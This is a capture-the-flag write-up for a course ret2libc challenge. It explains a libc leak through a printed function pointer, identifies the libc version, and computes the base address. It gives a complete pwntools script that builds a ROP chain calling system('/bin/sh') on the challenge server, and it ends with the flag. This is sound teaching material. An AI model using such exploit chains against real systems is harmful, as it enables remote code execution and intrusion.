![Screenshot from 2024-01-24 09-33-13](https://github.com/Curtico/cse4850-writeups/assets/31411535/3d94ba26-0ecb-431e-a417-cbb1840bcecb)

## Leaking libc

The first step in any challenge is to get your bearings by running the program normally at least once.

![Screenshot from 2024-01-24 09-35-47](https://github.com/Curtico/cse4850-writeups/assets/31411535/48235687-2714-44a7-a23c-b77ae4d50e21)

That "random value" looks an awful lot like a libc address.  Pretty suspicious.  Let's take a closer look in Binary Ninja.

![Screenshot from 2024-01-24 09-38-10](https://github.com/Curtico/cse4850-writeups/assets/31411535/8ad92bc2-be30-4b3a-a5af-15a53ed27e87)

Just as I thought, the program is not *calling* `rand()`.  Looks like the programmer forgot to include parentheses, and accidentally passed `rand`'s function pointer to `printf` instead.  This makes my job much easier, since the libc leak is just handed out for free.

## Calculating the base

Before I can figure out the base address of libc, I actually have to figure out which *version* of libc is being used on the remote server.  Thankfully, this is pretty easy.  All I have to do is use a libc database such as [this one](https://libc.blukat.me/) to see which versions of libc use the same nibbles on the address of `rand` as the one on the remote server.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/433b6bc6-28e5-43b3-9757-15a4c72d675b)

Looks like the address of `rand` on the remote server always ends in `0x730`.  I'll use this to search the database.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/12a415b5-f0f9-473f-af2c-5ca667b07aff)

I already know that the remote server uses amd64 architecture, so from these results I can see that I need to use **GLIBC-2.28**.  I'll download it and use it in my script.  Let's subtract the offset to see if we get a valid base.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/5029a677-d2c6-4900-a4aa-672e2869eaca)

The offset of `rand` in this version of libc is `0x45730`.  Subtracting this value from `0x7fcb22ca4730` gives us `0x7fcb22c5f000`, which is a valid libc base since it starts with `7f` and ends in `000`.  Now I can finally start writing the script.

## Writing the script

First things first, I load up my [exploit template](https://github.com/Curtico/vimrc/blob/master/templates/exploit.py).

```py
#!/usr/bin/env python3

from pwn import *

context.terminal = ["tmux", "splitw", "-h"]
e = ELF(args.BIN)

if args.LIBC:
    libc = ELF(args.LIBC)
else:
    libc = e.libc

r = ROP([e, libc])

gs = '''
continue
'''

RHOST = ''
RPORT = ''

def start():
    if args.GDB:
        return gdb.debug(e.path, gdbscript=gs)
    elif args.REMOTE:
        return remote(RHOST, RPORT)
    else:
        return process(e.path)
p = start()

# Fun stuff goes here


p.interactive()
```

Grab the leak from `stdout`.

```py
p.recvuntil(b'Random Value: ')
leak = int(p.recvline().strip(b'\n'), 16)
log.info(f"Leak: {hex(leak)}")
```

Subtract the offset to get the base.

```py
libc.address = leak - libc.sym['rand']
log.info(f"Libc base: {hex(libc.address)}")
```

Now all that's left is to build the ropchain.  I found out earlier that the offset to overflow RSP is 16.  I'm pulling all of my gadgets from libc here since the challenge binary was compiled differently on the remote servers and any local addresses will not match.  I'm also adding a `ret` before calling `system` to avoid the dreaded `movaps`.

```py
chain = cyclic(16)
chain += p64(r.find_gadget(['pop rdi', 'ret'])[0] + libc.address)
chain += p64(next(libc.search(b'/bin/sh\00')))
chain += p64(r.find_gadget(['ret'])[0] + libc.address)
chain += p64(libc.sym['system'])
```

## Results

The final script is as follows:

```py
#!/usr/bin/env python3

from pwn import *

context.terminal = ["tmux", "splitw", "-h"]
e = ELF(args.BIN)

if args.LIBC:
    libc = ELF(args.LIBC)
else:
    libc = e.libc

r = ROP(libc)

gs = '''
continue
'''

RHOST = ''
RPORT = ''

def start():
    if args.GDB:
        return gdb.debug(e.path, gdbscript=gs)
    elif args.REMOTE:
        return remote("cse4850-ret2libc-1.chals.io", 443, ssl=True, sni="cse4850-ret2libc-1.chals.io")
    else:
        return process(e.path)
p = start()

# Fun stuff goes here
p.recvuntil(b'Random Value: ')
leak = int(p.recvline().strip(b'\n'), 16)
log.info(f"Leak: {hex(leak)}")

chain = cyclic(16)

libc.address = leak - libc.sym['rand']
log.info(f"Libc base: {hex(libc.address)}")

chain += p64(r.find_gadget(['pop rdi', 'ret'])[0] + libc.address)
chain += p64(next(libc.search(b'/bin/sh\00')))
chain += p64(r.find_gadget(['ret'])[0] + libc.address)
chain += p64(libc.sym['system'])

p.sendline(chain)

p.interactive()
```

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/0fa7eb50-7686-4a0d-8dee-735c8d0a03f8)

**flag{1ts_A_RAND0m_w0rlD}**
